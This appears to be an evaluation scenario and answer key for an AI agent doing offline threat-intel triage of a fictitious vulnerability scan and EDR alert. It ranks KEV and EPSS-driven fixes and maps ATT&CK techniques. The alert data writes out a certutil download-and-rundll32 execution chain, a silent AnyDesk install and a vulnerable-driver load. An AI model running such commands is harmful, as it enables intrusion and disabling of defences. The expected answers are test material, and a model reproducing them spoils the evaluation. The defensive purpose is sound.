# 07 Offline threat-intel enrichment

What this shows: with no internet, the agent uses its baked reference data (CISA KEV, EPSS, ATT&CK, LOLBAS, LOLDrivers, LOLRMM, AWS ranges) to say what in a scan and an alert is actually urgent, instead of sorting by CVSS.

## Upload
`files/vuln_scan_export.csv`, `files/edr_alert.json`, `files/iocs.txt`

## Prompt
Here is a vulnerability scan export and an EDR alert. Using your offline threat intel, tell me what is actually urgent and why, which ATT&CK techniques are in play, and rank the top 5 fixes. State the date of your reference data.

Follow-up: Write a Sigma rule for the process chain in the alert, and a one-paragraph note for management.

## A good answer contains
States its reference snapshot date (sandbox `ref-data`: 2026-12-11). Facts below were checked on 2026-12-14 against KEV catalog 2026.12.11 and EPSS scores of 2026-12-13; the sandbox snapshot may differ slightly.

Scan (12 hosts, 40 findings, 40 distinct CVEs):
- 17 CVEs are on CISA KEV, almost all with EPSS >= 0.97 and "known ransomware use": CVE-2024-3400 (PAN-OS, fw-edge01), CVE-2023-20198 + CVE-2023-20273 (Cisco IOS XE, rtr-core01), CVE-2023-46805 + CVE-2024-21887 (Ivanti, vpn-gw01), CVE-2023-4966 (Citrix Bleed, nsg-adc01), CVE-2023-34362 (MOVEit, mft-srv01), CVE-2021-44228 (Log4Shell, app-java01), CVE-2024-4577 (PHP-CGI, web-ext01), CVE-2023-27350 (PaperCut, print-srv01), CVE-2020-1472 (Zerologon) + CVE-2021-34527 (PrintNightmare) on dc01, CVE-2017-11882 / CVE-2021-40444 / CVE-2022-30190 on wks-fin-042 (the alert host), CVE-2023-4911 (app-java01), CVE-2024-1086 (build-lnx01).
- Misleading CVSS: KEV items scored only 7.x by CVSS: CVE-2023-4966 (7.5), CVE-2023-20273 (7.2), CVE-2017-11882 / CVE-2021-40444 / CVE-2022-30190 / CVE-2023-4911 / CVE-2024-1086 (7.8).
- Misleading 9.8s, NOT on KEV and low EPSS (< 0.06), mostly the build-lnx01 library noise: CVE-2024-45491, CVE-2024-45492, CVE-2023-45853, CVE-2023-24538, CVE-2022-22822 (build-lnx01), CVE-2024-24790, CVE-2022-32221 (app-java01), CVE-2022-48174 (db-pg01). (CVE-2022-37434 EPSS ~0.19.) A naive CVSS sort puts these near the top.
- Middle tier (not KEV but high EPSS, watch list): CVE-2022-42889 Text4Shell (~0.999), CVE-2024-6387 regreSSHion (~0.97), CVE-2024-38077 (~0.84), CVE-2023-21716 (~0.84), CVE-2023-38545 (~0.75), CVE-2023-25690, CVE-2023-48795, CVE-2016-2183. Good if the agent notices them; not required.

Alert (EDR-2026-12-09-000731, wks-fin-042 10.20.30.42, user alex.demo):
- WINWORD.EXE (Invoice_Q4_2026.docm from email) -> cmd.exe -> certutil.exe -urlcache -split -f http://cdn-update.files.test/a.txt C:\ProgramData\a.dll -> rundll32.exe a.dll,Start -> AnyDesk.exe --install --silent, sc.exe create of RTCore64.sys.
- LOLBAS: certutil.exe "Download" (T1105); rundll32.exe "Execute" (T1218.011).
- LOLRMM: AnyDesk is listed (category RMM) -> T1219 Remote Access Software; it is not in the software inventory.
- LOLDrivers: RTCore64.sys, SHA256 01aa278b07b58dc46c84bd0b1b5c8e9ee4e62ea0bf7a695862444af32e87f1fd (MD5 2d8e4f38b36c334d0a32a7324832501d) is a known vulnerable driver (MSI Afterburner, "Elevate privileges", LOLDrivers MitreID T1068). Bring-your-own-vulnerable-driver, typically to kill EDR (T1562.001 acceptable; T1014 only as a possibility).
- 52.29.110.17 (rundll32 beacon, ~60 s) falls in AWS 52.29.0.0/16, EC2, eu-central-1: rented cloud infrastructure, not "Amazon is attacking us". 203.0.113.77 and 198.51.100.23 are documentation ranges; cdn-update.files.test is a reserved .test domain (no intel hit expected; "not in the snapshot" is not "clean").
- ATT&CK: T1566.001 (phishing attachment), T1204.002 (user opened file), T1059.003 (cmd), T1105, T1218.011, T1219, T1543.003 (service for driver), T1068, T1071.001 / T1573 for the HTTPS beacon.
- Link: the alert host also has unpatched KEV Office bugs (CVE-2017-11882 etc.).

Ranked top 5 (any order close to this is fine; the test is that every item is KEV and none is a non-KEV 9.8):
0. First, not a patch: isolate wks-fin-042, block 52.29.110.17 / cdn-update.files.test, remove AnyDesk, reset alex.demo credentials.
1. Edge devices with KEV + EPSS ~1: PAN-OS CVE-2024-3400 and Ivanti CVE-2023-46805 + CVE-2024-21887 (patch, and hunt for compromise).
2. Citrix Bleed CVE-2023-4966 (patch AND kill sessions) and Cisco IOS XE CVE-2023-20198/20273.
3. dc01 Zerologon CVE-2020-1472 + PrintNightmare (attacker is already inside).
4. MOVEit CVE-2023-34362, PHP-CGI CVE-2024-4577, Log4Shell CVE-2021-44228 (internet / DMZ facing).
5. Office on wks-fin-042 and fleet (CVE-2017-11882, CVE-2021-40444, CVE-2022-30190) + block vulnerable drivers (Microsoft driver blocklist / HVCI).

## Tools it will likely use
python/pandas or duckdb on the CSV, jq on the JSON, `ref-data` + files in /usr/share/blueteam/ref (cisa-kev.json, epss.csv.gz, lolbas.json, loldrivers.json, lolrmm.json, aws-ip-ranges.json, ATT&CK), python ipaddress.

## Expected run time
1-3 minutes.

## How it was made / safety
- `src/gen.py` (stdlib python) writes all three files; `src/build.sh` runs it in a throwaway python:3.13-slim container.
- All hosts, users and the alert are fictitious (corp.example, RFC1918, documentation IPs, .test). The only real-world identifiers are public CVE IDs, a public AWS EC2 range address (52.29.110.17, not tied to any person) and the public LOLDrivers hash of RTCore64.sys (no file included). a.dll and AnyDesk hashes are made up.
- Nothing executable is included.
- Validated (2026-12-14): downloaded CISA KEV JSON, EPSS CSV, LOLBAS, LOLDrivers, LOLRMM and AWS ip-ranges in a container; confirmed KEV membership and EPSS for all 40 CVEs, the LOLBAS categories/ATT&CK IDs for certutil and rundll32, the AnyDesk LOLRMM entry, the RTCore64.sys hash in LOLDrivers (T1068) and 52.29.110.17 inside AWS 52.29.0.0/16 EC2 eu-central-1.
- CVSS values in the CSV are the NVD (nvd@nist.gov) v3.x base scores, all 40 confirmed against the NVD API on 2026-12-14 (Microsoft scores some differently, e.g. CVE-2021-40444 8.8). Not run inside the real sandbox.
